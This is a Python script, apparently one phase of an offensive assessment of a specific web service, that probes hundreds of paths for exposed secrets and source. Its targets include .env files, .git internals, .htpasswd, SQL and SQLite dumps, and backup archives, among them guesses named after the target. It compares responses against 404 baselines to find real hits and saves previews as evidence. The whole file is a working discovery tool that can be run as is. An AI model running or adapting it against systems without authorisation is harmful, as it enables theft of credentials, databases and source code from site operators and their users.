#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase21a: server-side source / deployment-material acquisition attempt via static artifact discovery.
GET only. Classifies by baseline lengths: nginx 404, Express 404, SPA index, real file hit."""
import json, os, sys, time, threading
from concurrent.futures import ThreadPoolExecutor
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send
P = "http://127.0.0.1:7897"

BASE_PATHS = [
    # Node / build / deps
    "package.json", "package-lock.json", "npm-shrinkwrap.json", "yarn.lock", "pnpm-lock.yaml",
    ".npmrc", ".npmignore", ".yarnrc", ".yarnrc.yml", "bun.lockb",
    "tsconfig.json", "jsconfig.json", ".babelrc", "babel.config.js", "babel.config.json",
    "vite.config.js", "vite.config.ts", "vite.config.mjs", "webpack.config.js", "vue.config.js",
    "nuxt.config.js", "next.config.js", "rollup.config.js", "esbuild.config.js", "snowpack.config.js",
    "nodemon.json", "ecosystem.config.js", "ecosystem.config.json", "ecosystem.config.cjs", "pm2.json",
    "Dockerfile", "Dockerfile.prod", "docker-compose.yml", "docker-compose.yaml", ".dockerignore",
    "Makefile", "Procfile", "app.json", "vercel.json", "netlify.toml", "fly.toml", "render.yaml",
    # env / config
    ".env", ".env.local", ".env.prod", ".env.production", ".env.development", ".env.staging",
    ".env.bak", ".env.example", ".env.sample", ".env.old", ".env.save", ".env~",
    ".env.production.local", ".env.development.local", ".env.test",
    "env.js", "env.json", "config.js", "config.json", "config/index.js", "config/default.json",
    "config/production.json", "config/config.json", "config/app.js", "config/database.js",
    "settings.json", "app.config.js", "app.config.json", "server.config.js", "config.yml", "config.yaml",
    # server entrypoints
    "server.js", "app.js", "index.js", "main.js", "server.mjs", "app.mjs", "index.mjs",
    "server.cjs", "app.cjs", "index.cjs", "start.js", "bootstrap.js", "app.ts", "server.ts",
    "src/index.js", "src/app.js", "src/server.js", "src/main.js", "src/app.ts", "src/server.ts",
    "src/routes/index.js", "src/config/index.js", "src/app/index.js", "src/api/index.js",
    "server/index.js", "server/app.js", "server/routes/index.js", "app/index.js",
    "routes/index.js", "routes/api.js", "routes/admin.js", "routes/auth.js",
    "controllers/index.js", "middleware/index.js", "middlewares/index.js", "utils/index.js",
    "db.js", "database.js", "models/index.js", "services/index.js",
    # nginx / system
    "nginx.conf", "nginx/nginx.conf", "conf/nginx.conf", "etc/nginx/nginx.conf", "default.conf",
    "sites-available/default", "sites-enabled/default", "default", ".htaccess", ".htpasswd",
    ".user.ini", "php.ini", "supervisord.conf", "supervisor.conf", "crontab", "cron.d",
    "systemd.service", "app.service", "server.service", "yuji.service",
    # VCS
    ".git/HEAD", ".git/config", ".git/index", ".git/logs/HEAD", ".git/refs/heads/main",
    ".git/refs/heads/master", ".git/COMMIT_EDITMSG", ".git/description", ".git/packed-refs",
    ".git/FETCH_HEAD", ".git/ORIG_HEAD", ".svn/entries", ".svn/wc.db", ".hg/requires", ".hg/dirstate",
    ".DS_Store", "._.DS_Store", "Thumbs.db",
    # backups / archives / dumps
    "backup.zip", "backup.tar.gz", "backup.tar", "backup.rar", "backup.7z", "backup.sql",
    "backup.db", "backup.sqlite", "backup-old.zip", "backup_old.zip", "backup2026.zip",
    "backup-2026.zip", "backup_20261217.zip", "backup20261217.zip",
    "site.zip", "www.zip", "web.zip", "app.zip", "src.zip", "source.zip", "code.zip", "dist.zip",
    "build.zip", "release.zip", "server.zip", "api.zip", "backend.zip", "upload.zip",
    "yuji.zip", "yujiweb.zip", "yjkf.zip", "kft.zip", "project.zip", "latest.zip",
    "wwwroot.zip", "html.zip", "public_html.zip", "files.zip", "data.zip", "db.zip",
    "www.tar.gz", "site.tar.gz", "app.tar.gz", "server.tar.gz", "src.tar.gz", "source.tar.gz",
    "html.tar.gz", "data.tar.gz", "web.tar.gz", "yuji.tar.gz", "wwwroot.tar.gz",
    "db.sql", "dump.sql", "database.sql", "data.sql", "init.sql", "mysql.sql", "yuji.sql",
    "sqlite.db", "database.sqlite", "database.sqlite3", "data.sqlite", "data.db", "app.db",
    "dev.db", "prod.db", "yuji.db", "yuji.sqlite", "db.sqlite", "db.sqlite3", "prisma/dev.db",
    "session.db", "sessions.db", "storage.db", "main.db", "test.db",
    # docs / api specs
    "swagger.json", "swagger.yaml", "openapi.json", "openapi.yaml", "api-docs", "api-docs.json",
    "docs", "docs/index.html", "swagger-ui.html", "swagger/index.html", "redoc",
    "v2/api-docs", "api/swagger.json", "api/openapi.json", "api/docs",
    ".well-known/security.txt", "robots.txt", "sitemap.xml", "manifest.json", "manifest.webmanifest",
    "service-worker.js", "sw.js", "workbox-*.js", "ads.txt", "humans.txt", "crossdomain.xml",
    # misc common leaks
    "README.md", "CHANGELOG.md", "LICENSE", "VERSION", "version.json", "build.json",
    "webpack-stats.json", "stats.json", "asset-manifest.json", "precache-manifest.js",
    "info.php", "phpinfo.php", "test.html", "index.html.bak", "index.js.bak", "server.js.bak",
    "app.js.bak", "package.json.bak", "package.json.old", "config.js.bak", "config.json.bak",
    ".env.bak2", "www.rar", "webroot.zip", "root.zip", "bak.zip", "old.zip", "new.zip",
]
PREFIXES = ["", "static/", "public/", "dist/", "build/", "assets/", "api/", "server/", "app/", "web/", "html/", "www/"]
# full cross-product too big: restrict prefixes to most-likely files
PREFIXED = [p + n for p in ["static/", "public/", "dist/", "build/", "assets/", "api/", "server/", "app/", "web/", "html/", "www/"]
            for n in ["package.json", ".env", "config.js", "config.json", "server.js", "app.js", "index.js",
                      "backup.zip", "www.zip", "source.zip", "src.zip", "app.zip", "Dockerfile",
                      "docker-compose.yml", "swagger.json", "openapi.json", ".git/HEAD"]]
PATHS = sorted(set(["/" + p for p in BASE_PATHS] + ["/" + p for p in PREFIXED]))

# baselines
base = {}
for name, path in [("root", "/"), ("spa_unknown", "/q7k2nonexistent-xyz"), ("api_unknown", "/api/q7k2nonexistent-xyz")]:
    r = send("GET", path, proxy=P, timeout=25)
    b = r.get("body") or b""
    base[name] = {"status": r.get("status"), "len": len(b)}
    print("baseline", name, base[name], flush=True)
r = send("GET", "/api/auth/me", proxy=P, timeout=25)
print("api headers sample:", {k: v for k, v in (r.get("headers") or {}).items() if k.lower() in ("server", "x-powered-by", "content-type", "etag", "x-frame-options", "content-security-policy")}, flush=True)

lock = threading.Lock()
results = []
hit_re = ("application/json", "application/zip", "application/gzip", "application/x-tar", "application/octet-stream",
          "text/plain", "application/x-sqlite3", "text/javascript", "application/javascript")

def probe(path):
    r = send("GET", path, proxy=P, timeout=25)
    b = r.get("body") or b""
    st = r.get("status"); ct = (r.get("headers") or {}).get("content-type", "")
    ln = len(b)
    kind = "other"
    if st == 404:
        if ln == base["spa_unknown"]["len"] and ln > 2500:
            kind = "spa_fallback"
        elif ln == base["api_unknown"]["len"] or (140 <= ln <= 220 and b"<!DOCTYPE html>" in b):
            kind = "express_404"
        else:
            kind = "nginx_404_%d" % ln
    elif st == 200:
        if ln == base["root"]["len"] and b"<div id=\"app\"" in b:
            kind = "spa_index"
        else:
            kind = "HIT_200"
    elif st in (301, 302, 307, 308):
        kind = "redirect_%s" % st
    elif st in (401, 403):
        kind = "denied_%s" % st
    elif st == 400:
        kind = "bad_400"
    rec = {"path": path, "status": st, "len": ln, "ctype": ct, "kind": kind,
           "preview": b[:200].decode("utf-8", "replace") if kind in ("HIT_200", "redirect_301", "redirect_302", "denied_401", "denied_403") else ""}
    with lock:
        results.append(rec)
        if kind not in ("nginx_404_548", "express_404", "spa_fallback", "spa_index"):
            print("CAND", st, ln, kind, path, "|", ct, "|", rec["preview"][:80].replace("\n", " "), flush=True)
    return rec

t0 = time.time()
with ThreadPoolExecutor(max_workers=8) as ex:
    list(ex.map(probe, PATHS))
print("total", len(PATHS), "in", int(time.time() - t0), "s", flush=True)
import collections
print(collections.Counter(r["kind"] for r in results), flush=True)
json.dump({"baselines": base, "results": results}, open(os.path.join(HERE, "evidence", "p21a_static_artifacts.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved", flush=True)
